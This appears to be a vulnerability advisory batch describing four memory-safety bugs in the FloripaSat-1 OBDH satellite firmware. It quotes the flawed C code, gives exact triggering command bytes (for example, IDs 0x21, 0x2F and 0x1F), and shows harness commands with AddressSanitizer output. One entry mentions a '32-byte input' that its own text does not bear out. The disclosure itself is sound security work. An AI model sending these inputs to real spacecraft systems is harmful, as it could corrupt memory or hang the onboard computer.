### Overview

- Vendor : SpaceLab, Universidade Federal de Santa Catarina
- Product : FloripaSat-1 OBDH firmware
- Entries : 4 independent vulnerability entries

### Batch Summary

This batch contains four independent vulnerabilities in the FloripaSat-1 OBDH firmware version 1.1.0, commit e24bf3e. They affect telecommand decoding, data-request response packing and two command-response loops. Each defect is reachable through the corresponding command dispatch path and has independent reproduction input and observed output.

FLORI-01: decode_telecommand() copies len bytes from raw_package + 8 into telecommand.data instead of the payload length len - 8 and does not enforce the 220-byte destination capacity. Eight excess iterations read beyond the input packet; longer inputs also write beyond data[220]. A 225-byte input reproduces the heap over-read at link.c:53, and a 231-byte input reproduces the stack destination write.

FLORI-02: send_requested_data() passes the 220-byte to_send_package buffer to get_packet() for a first DATA_REQUEST package. WHOLE_ORBIT_DATA_FLAG causes ALL_FLAGS packing, including the 204-byte payload_brave object, without an accumulated-size check. A nonzero packages_count reaches this path without requiring the request itself to set WHOLE_ORBIT. The write reaches index 220, and AddressSanitizer reports the resulting one-byte stack overflow at store_data_task.c:165.

FLORI-03: pu5gma_message() uses the nonzero string size expression sizeof(pwh)-1 as the loop condition without comparing the index with the source array length. Command 0x2F reaches this handler outside hibernation; a single 8-byte command causes the loop to read beyond the 16-byte pwh array at communications_task.c:1015, and the uninstrumented handler remains in the loop until the observation timeout.

FLORI-04: unknown_telecommand() likewise uses sizeof(ays)-1 without a source-index bound in its response-copy loop. An unregistered command reaching the default branch, exemplified by command 0x1F, causes reads beyond the 14-byte ays array at communications_task.c:967; the uninstrumented handler does not return within the observation window.

### Entry index

| Entry | Vulnerability | Standalone report |
|---|---|---|
| FLORI-01 | Telecommand decoder copies eight excess bytes and can overflow the destination | `entries/FLORI-01_decode_telecommand_offby8/entry.md` |
| FLORI-02 | WHOLE_ORBIT response packing overflows the request buffer | `entries/FLORI-02_data_request_pack_overflow/entry.md` |
| FLORI-03 | pu5gma_message response loop lacks a source-index bound | `entries/FLORI-03_pu5gma_message_loop_bound/entry.md` |
| FLORI-04 | unknown_telecommand response loop lacks a source-index bound | `entries/FLORI-04_unknown_telecommand_loop_bound/entry.md` |

### FLORI-01 — Telecommand decoder copies eight excess bytes and can overflow the destination

Standalone entry and attachments: `entries/FLORI-01_decode_telecommand_offby8/`.

#### Overview

- Vendor : SpaceLab, Universidade Federal de Santa Catarina
- Product : FloripaSat-1 OBDH firmware
- Version : 1.1.0, commit e24bf3e
- Vulnerability Class : Out-of-bounds Read (CWE-125), Out-of-bounds Write (CWE-787)

#### Description

A vulnerability was identified in the FloripaSat-1 OBDH firmware (version 1.1.0, Production). The affected function is `decode_telecommand()` in `obdh/firmware/util/link.c`. Its payload-copy loop uses the complete packet length `len` instead of the payload length `len - 8`, and it does not check the 220-byte capacity of `telecommand.data`. A raw packet with `len >= 8` reaches the loop; the communications task calls the decoder after `try_to_receive()` whenever the returned length is at least 8. The 8 excess iterations read past the end of the input packet. For longer packets, the same loop also writes beyond `data[220]`. AddressSanitizer reproduces a heap out-of-bounds read at `link.c:53` for a 225-byte input and a stack out-of-bounds write at the same statement for a 231-byte input.

#### Vulnerability details

`obdh/firmware/util/link.c:34-59` — the decoder copies `len` bytes from `raw_package + 8` into `telecommand.data`:

```c
telecommand_t  decode_telecommand(uint8_t *raw_package, uint16_t len) {
    telecommand_t telecommand;

    telecommand.id = raw_package[0];
    telecommand.src_callsign[0] = raw_package[1];
    telecommand.src_callsign[1] = raw_package[2];
    telecommand.src_callsign[2] = raw_package[3];
    telecommand.src_callsign[3] = raw_package[4];
    telecommand.src_callsign[4] = raw_package[5];
    telecommand.src_callsign[5] = raw_package[6];
    telecommand.src_callsign[6] = raw_package[7];

    uint16_t i = 0;
    for(i=0; i<len; i++)
    {
        telecommand.data[i] = raw_package[i+8];
    }

    telecommand.data_len = len-8;

    return telecommand;
}
```

The first `len - 8` iterations cover the declared payload. The remaining 8 iterations use `i = len - 8` through `len - 1`, so `raw_package[i + 8]` ranges from `raw_package[len]` through `raw_package[len + 7]`, beyond the input length.

`obdh/firmware/include/floripasat_def.h:108-113` — the destination array has a fixed capacity of 220 bytes:

```c
typedef struct {
    uint8_t id;
    uint8_t src_callsign[7];
    uint8_t data[220];
    uint16_t data_len;
} telecommand_t;
```

When `len > 220`, the loop index also reaches `data[220]` and above. The exact first fault observed by AddressSanitizer depends on the input length and object layout: a 225-byte allocation stops at the source read beyond the packet, while a 231-byte input reaches writes beyond the stack object before the corresponding source read is reported.

`obdh/firmware/src/communications_task.c:128-132` — the task dispatches the decoded command:

```c
data_len = try_to_receive(data);
if (data_len >= 8) {
    received_telecommand = decode_telecommand(data, data_len);

    switch(received_telecommand.id) {
```

No payload-length subtraction or destination-capacity check occurs before the copy.

#### PoC

Place the attached `entries/FLORI-01_decode_telecommand_offby8/poc/` directory as `harness_link/` beside `obdh/` in the firmware source tree, then run:

```bash
cd harness_link
bash build.sh
ASAN_OPTIONS=detect_leaks=0:halt_on_error=1 ./fuzz_link_asan poc_len225.bin
ASAN_OPTIONS=detect_leaks=0:halt_on_error=1 ./fuzz_link_asan poc_len231.bin
```

The file-input driver allocates exactly the file length for the raw packet and calls `decode_telecommand()` with that length. The attached `poc_len225.bin` and `poc_len231.bin` are the representative inputs used below.

#### Observation

For `len=225`, AddressSanitizer reports the source read beyond the 225-byte allocation:

```text
ERROR: AddressSanitizer: heap-buffer-overflow
READ of size 1
    #0 in decode_telecommand ../obdh/firmware/util/link.c:53
0x... is located 0 bytes after 225-byte region [...]
SUMMARY: AddressSanitizer: heap-buffer-overflow ../obdh/firmware/util/link.c:53 in decode_telecommand
```

For `len=231`, AddressSanitizer reports the destination write:

```text
ERROR: AddressSanitizer: stack-buffer-overflow
WRITE of size 1
    #0 in decode_telecommand ../obdh/firmware/util/link.c:53
    #1 in main harness_link/fuzz_main.c:18
'telecommand' (line 35) <== Memory access overflows this variable
SUMMARY: AddressSanitizer: stack-buffer-overflow ../obdh/firmware/util/link.c:53 in decode_telecommand
```

Both reports identify the assignment at `link.c:53`. The first demonstrates the 8-byte over-read past the input packet; the second demonstrates that a longer input also corrupts the stack destination through the unbounded `data[i]` write.

The heap over-read for the 32-byte input is shown below; the longer-input destination write is reproduced by the attached 231-byte input.

![Heap over-read in decode_telecommand](entries/FLORI-01_decode_telecommand_offby8/image/decode_telecommand_offby8/screenshot.png)

#### References

- https://github.com/floripasat/obdh (FloripaSat-1 OBDH firmware, version 1.1.0)

### FLORI-02 — WHOLE_ORBIT response packing overflows the request buffer

Standalone entry and attachments: `entries/FLORI-02_data_request_pack_overflow/`.

#### Overview

- Vendor : SpaceLab, Universidade Federal de Santa Catarina
- Product : FloripaSat-1 OBDH firmware
- Version : 1.1.0, commit e24bf3e
- Vulnerability Class : Out-of-bounds Write (CWE-787)

#### Description

A vulnerability was identified in the data-request response path of the FloripaSat-1 OBDH firmware (version 1.1.0, Production). `send_requested_data()` passes `to_send_package[220]` to `get_packet()` for the first requested package. Because this call includes `WHOLE_ORBIT_DATA_FLAG`, `get_packet()` sets its local flags to `ALL_FLAGS` and packs every module, including the 204-byte `payload_brave` object, without checking the accumulated size. A DATA_REQUEST with a nonzero `packages_count` reaches this first-package path in normal operation; no WHOLE_ORBIT flag needs to be set in the request. The accumulated write reaches index 220 of `to_send_package`, and AddressSanitizer reports a one-byte stack out-of-bounds write in `pack_module_data()` at `store_data_task.c:165`.

#### Vulnerability details

`obdh/firmware/src/communications_task.c:142-148` — command ID `0x21` reaches the data-request handler in normal operation:

```c
case FLORIPASAT_PACKET_UPLINK_DATA_REQUEST:
    debug_print_event_from_module(DEBUG_INFO, "Tasks", "New \"Data request\" telecommand received!");
    debug_new_line();

    if (operation_mode == NORMAL_OPERATION_MODE) {
        send_requested_data(received_telecommand);
    }
```

`obdh/firmware/src/communications_task.c:401-429` — the first package uses a 220-byte destination and a flag subset that still contains `WHOLE_ORBIT_DATA_FLAG`:

```c
request_data_packet_t rqt_packet;
uint32_t read_position;
uint16_t package_size = 0;
uint8_t to_send_package[220];
uint8_t pkt_pl[160];
...
rqt_packet = decode_request_data_telecommand(telecommand.data);

read_position = calculate_read_position(rqt_packet);

if (rqt_packet.packages_count-- > 0) {
    package_size = get_packet(to_send_package, ALL_FLAGS & (~PAYLOAD_BRAVE_FLAG), read_position++);
```

`WHOLE_ORBIT_DATA_FLAG` is bit `BITF` of `ALL_FLAGS`; removing only `PAYLOAD_BRAVE_FLAG` leaves it set.

`obdh/firmware/src/store_data_task.c:160-168` and `:185-205` — the packer writes by module size without checking `*total_package_size` against the remaining destination capacity:

```c
void pack_module_data(uint16_t flags, uint16_t bit_flag, uint8_t *module_data, uint8_t module_size, uint8_t* to_send_packet, uint16_t *total_package_size) {
    uint16_t i;

    if(has_flag(flags,bit_flag)) {
        for(i = 0; i < module_size; i++) {
            to_send_packet[*total_package_size + i] = module_data[i];
        }
        *total_package_size += module_size;
    }
}
```

```c
if(has_flag(WHOLE_ORBIT_DATA_FLAG, rqst_flags)) {
    flags = ALL_FLAGS;
}
...
pack_module_data(flags, PAYLOAD_RUSH_FLAG,  p_data_packet->payload_rush, sizeof(p_data_packet->payload_rush), to_send_packet, &package_size);
pack_module_data(flags, PAYLOAD_BRAVE_FLAG, (uint8_t *) &p_data_packet->payload_brave, sizeof(p_data_packet->payload_brave), to_send_packet, &package_size);
```

The preceding non-payload fields total 194 bytes in this build. The `payload_brave` copy then starts at offset 194 and writes through offset 397, crossing the 220-byte destination boundary at offset 220.

`obdh/firmware/include/floripasat_def.h:140-158` — the packed source structure contains the large payload object:

```c
typedef struct {
    uint16_t package_flags;
    uint8_t obdh_uptime             [4];
    uint8_t obdh_status             [6];
    uint8_t imu                     [12];
    uint8_t obdh_misc               [6];
    uint8_t solar_panels_sensors    [12];
    uint8_t main_radio              [19];
    uint8_t solar_panels            [18];
    uint8_t eps_misc                [8];
    uint8_t battery_monitor         [21];
    uint8_t temperatures            [21];
    uint8_t energy_level            [1];
    uint8_t payload_rush            [64];
    payload_brave_downlink_t payload_brave;
} data_packet_t;
```

#### PoC

Place the attached `entries/FLORI-02_data_request_pack_overflow/poc/` contents in a `harness_sequence/` directory beside `obdh/`, build the driver there, and run from the source-tree root.

The 16-byte command consists of the 8-byte command header followed by the request fields:

```text
21 50 55 34 35 47 4d 41  00 00 01 00 00 00 00 00
```

The request flags are `0x0000`, `packages_count` is `0x01`, and the remaining origin/offset fields are zero. Deliver the attached hex input as one decoded uplink command to the command dispatcher:

```bash
bash harness_sequence/build.sh
ASAN_OPTIONS=detect_leaks=0:halt_on_error=1 ./harness_sequence/harness_sequence_asan < harness_sequence/poc.hex
```

The input is accepted as command `0x21`, and the first package is requested because `packages_count=1`.

#### Observation

AddressSanitizer reports the first out-of-bounds write at offset 220 of `to_send_package`:

```text
INPUT k=0 len=16 id=0x21
ERROR: AddressSanitizer: stack-buffer-overflow
WRITE of size 1
    #0 in pack_module_data ../obdh/firmware/src/store_data_task.c:165
    #1 in get_packet ../obdh/firmware/src/store_data_task.c:205
    #2 in send_requested_data ../obdh/firmware/src/communications_task.c:429
    #3 in communications_task ../obdh/firmware/src/communications_task.c:147
'to_send_package' (line 404) <== Memory access overflows this variable
SUMMARY: AddressSanitizer: stack-buffer-overflow ../obdh/firmware/src/store_data_task.c:165 in pack_module_data
```

The stack offsets belong to this build; the decisive facts are the write at `store_data_task.c:165`, the call through `get_packet():205` and `send_requested_data():429`, and the reported overflow of `to_send_package`.

The following captures show the actual replay and the diagnostic output described above.

![Stack buffer overflow during data-request response packing](entries/FLORI-02_data_request_pack_overflow/image/data_request_pack_overflow/poc_20261221.png)

#### References

- https://github.com/floripasat/obdh (FloripaSat-1 OBDH firmware, version 1.1.0)

### FLORI-03 — pu5gma_message response loop lacks a source-index bound

Standalone entry and attachments: `entries/FLORI-03_pu5gma_message_loop_bound/`.

#### Overview

- Vendor : SpaceLab, Universidade Federal de Santa Catarina
- Product : FloripaSat-1 OBDH firmware
- Version : 1.1.0, commit e24bf3e
- Vulnerability Class : Out-of-bounds Read (CWE-125)

#### Description

A vulnerability was identified in `pu5gma_message()` in the FloripaSat-1 OBDH firmware (version 1.1.0, Production). The loop that copies the constant string `pwh` uses the nonzero constant `sizeof(pwh)-1` as its condition and never compares `i` with the array length. Command ID `0x2F` reaches this handler whenever the system is not in hibernation. The loop reads `pwh[16]` beyond the 16-byte array and continues advancing the 16-bit index instead of terminating. A single 8-byte command is sufficient; AddressSanitizer/UBSan reports the out-of-bounds read at `communications_task.c:1015`, and the uninstrumented process remains in the handler until the observation timeout.

#### Vulnerability details

`obdh/firmware/src/communications_task.c:188-190` — command ID `0x2F` is dispatched directly to `pu5gma_message()`:

```c
case 0x2F:
    pu5gma_message(received_telecommand);

    break;
```

`obdh/firmware/src/communications_task.c:986-990` and `:1013-1018` — the hibernation check is the only early return, and the copy loop has a constant condition:

```c
void pu5gma_message(telecommand_t telecommand)
{
    if (read_current_operation_mode() == HIBERNATION_MODE) {
        return;
    }
```

```c
uint8_t pwh[] = "PU5GMA was here";
for(i=0; sizeof(pwh)-1; i++) {
    pkt_pl[i+1+7+7] = pwh[i];
}

ngham_TxPktGen(&ngham_packet, pkt_pl, 1+7+7+sizeof(pwh)-1);
```

`obdh/firmware/src/communications_task.c:992-1000` — the handler declares the packet buffers and the 16-bit loop index `i` at line 1000:

```c
    NGHam_TX_Packet ngham_packet;
    uint8_t ngham_pkt_str[95];
    uint16_t ngham_pkt_str_len;
    uint8_t pkt_pl[35];

    // Packet ID
    pkt_pl[0] = 0x1E;

    uint16_t i = 0;
```

The string has 15 visible characters plus its terminating NUL, so `sizeof(pwh)` is 16. The condition `sizeof(pwh)-1` is always 15. After the 15 valid character elements at indices 0 through 14 and the terminator at index 15, incrementing `i` makes the next iteration read `pwh[16]`. The index `i` was declared as `uint16_t` at `communications_task.c:1000`; it increments and wraps rather than reaching a loop bound.

The destination expression `pkt_pl[i+1+7+7]` is also unbounded, but the reported sanitizer stop occurs on the source read at `pwh[i]` before a separate destination-write report.

#### PoC

Place the attached `entries/FLORI-03_pu5gma_message_loop_bound/poc/` contents in `harness_sequence/` beside `obdh/`, build the driver, and run from the source-tree root.

The complete 8-byte decoded command is:

```text
2f 50 55 34 35 47 4d 41
```

Deliver the attached hex line as one decoded uplink command to the communications task:

```bash
bash harness_sequence/build.sh
ASAN_OPTIONS=detect_leaks=0:halt_on_error=1 ./harness_sequence/harness_sequence_asan < harness_sequence/poc.hex
```

For the uninstrumented build, use a 3-second observation window:

```bash
timeout 3 ./harness_sequence/harness_sequence_plain < harness_sequence/poc.hex
```

#### Observation

UBSan identifies the first out-of-range index, and AddressSanitizer confirms the read beyond `pwh`:

```text
INPUT k=0 len=8 id=0x2F
communications_task.c:1015:30: runtime error: index 16 out of bounds for type 'uint8_t [16]'
    #0 in pu5gma_message ../obdh/firmware/src/communications_task.c:1015
    #1 in communications_task ../obdh/firmware/src/communications_task.c:189
ERROR: AddressSanitizer: stack-buffer-overflow
READ of size 1
    #0 in pu5gma_message ../obdh/firmware/src/communications_task.c:1015
'pwh' (line 1013) <== Memory access at offset ... overflows this variable
SUMMARY: AddressSanitizer: stack-buffer-overflow ../obdh/firmware/src/communications_task.c:1015 in pu5gma_message
```

The uninstrumented run does not return within 3 seconds. Together with the constant nonzero loop condition and the absence of an index comparison, this confirms that the handler remains in the copy loop after the first out-of-bounds read.

The following captures show the actual replay and the diagnostic output described above.

![Out-of-bounds read in pu5gma_message](entries/FLORI-03_pu5gma_message_loop_bound/image/pu5gma_message_loop_bound/poc_20261221.png)

#### References

- https://github.com/floripasat/obdh (FloripaSat-1 OBDH firmware, version 1.1.0)

### FLORI-04 — unknown_telecommand response loop lacks a source-index bound

Standalone entry and attachments: `entries/FLORI-04_unknown_telecommand_loop_bound/`.

#### Overview

- Vendor : SpaceLab, Universidade Federal de Santa Catarina
- Product : FloripaSat-1 OBDH firmware
- Version : 1.1.0, commit e24bf3e
- Vulnerability Class : Out-of-bounds Read (CWE-125)

#### Description

A vulnerability was identified in `unknown_telecommand()` in the FloripaSat-1 OBDH firmware (version 1.1.0, Production). The response-copy loop uses the constant `sizeof(ays)-1` as its condition without an upper bound on the index. Any unregistered command ID that reaches the default switch branch invokes this handler outside hibernation. The loop reads `ays[14]` beyond the 14-byte array and continues advancing its 16-bit index. A single 8-byte command with ID `0x1F` reproduces the issue; AddressSanitizer/UBSan reports the out-of-bounds read at `communications_task.c:967`, and the uninstrumented handler does not return within the observation window.

#### Vulnerability details

`obdh/firmware/src/communications_task.c:224-230` — unregistered IDs enter the default branch:

```c
default:
    debug_print_event_from_module(DEBUG_WARNING, "Tasks", "Unknown telecommand received! Nothing to do!");
    debug_new_line();

    unknown_telecommand(received_telecommand);

    break;
```

`obdh/firmware/src/communications_task.c:938-942` and `:965-970` — the handler returns early only in hibernation, then executes the constant-condition loop:

```c
void unknown_telecommand(telecommand_t telecommand)
{
    if (read_current_operation_mode() == HIBERNATION_MODE) {
        return;
    }
```

```c
uint8_t ays[] = "Are you sure?";
for(i=0; sizeof(ays)-1; i++) {
    pkt_pl[i+1+7+7] = ays[i];
}

ngham_TxPktGen(&ngham_packet, pkt_pl, 1+7+7+sizeof(ays)-1);
```

`obdh/firmware/src/communications_task.c:944-952` — the handler declares the packet buffers and the 16-bit index `i` at line 952:

```c
    NGHam_TX_Packet ngham_packet;
    uint8_t ngham_pkt_str[95];
    uint16_t ngham_pkt_str_len;
    uint8_t pkt_pl[35];

    // Packet ID
    pkt_pl[0] = 0x1F;

    uint16_t i = 0;
```

`ays` contains 13 visible characters and a terminating NUL, so `sizeof(ays)` is 14 and the loop condition is always 13. Indices 0 through 12 are the visible characters and index 13 is the terminator; the following iteration reads `ays[14]`. The index is the same `uint16_t i` declared at `communications_task.c:952`, so it continues incrementing and wrapping instead of satisfying an index-based termination condition.

The write through `pkt_pl[i+1+7+7]` has the same missing bound, but the sanitizer report stops at the source read from `ays[i]`.

#### PoC

Place the attached `entries/FLORI-04_unknown_telecommand_loop_bound/poc/` contents in `harness_sequence/` beside `obdh/`, build the driver, and run from the source-tree root.

The 8-byte command uses an ID that is not handled by an earlier switch case:

```text
1f 50 55 34 35 47 4d 41
```

Deliver the attached hex line as one decoded uplink command:

```bash
bash harness_sequence/build.sh
ASAN_OPTIONS=detect_leaks=0:halt_on_error=1 ./harness_sequence/harness_sequence_asan < harness_sequence/poc.hex
```

For the uninstrumented build, use a 3-second observation window:

```bash
timeout 3 ./harness_sequence/harness_sequence_plain < harness_sequence/poc.hex
```

#### Observation

UBSan reports index 14 for the 14-byte array, followed by the AddressSanitizer read report:

```text
INPUT k=0 len=8 id=0x1F
communications_task.c:967:30: runtime error: index 14 out of bounds for type 'uint8_t [14]'
    #0 in unknown_telecommand ../obdh/firmware/src/communications_task.c:967
    #1 in communications_task ../obdh/firmware/src/communications_task.c:228
ERROR: AddressSanitizer: stack-buffer-overflow
READ of size 1
    #0 in unknown_telecommand ../obdh/firmware/src/communications_task.c:967
'ays' (line 965) <== Memory access at offset ... overflows this variable
SUMMARY: AddressSanitizer: stack-buffer-overflow ../obdh/firmware/src/communications_task.c:967 in unknown_telecommand
```

The uninstrumented run remains in the handler beyond 3 seconds. The constant nonzero condition, the missing index comparison and the observed timeout show that processing does not complete after leaving the `ays` array.

The following captures show the actual replay and the diagnostic output described above.

![Out-of-bounds read in unknown_telecommand](entries/FLORI-04_unknown_telecommand_loop_bound/image/unknown_telecommand_loop_bound/poc_20261221.png)

#### References

- https://github.com/floripasat/obdh (FloripaSat-1 OBDH firmware, version 1.1.0)
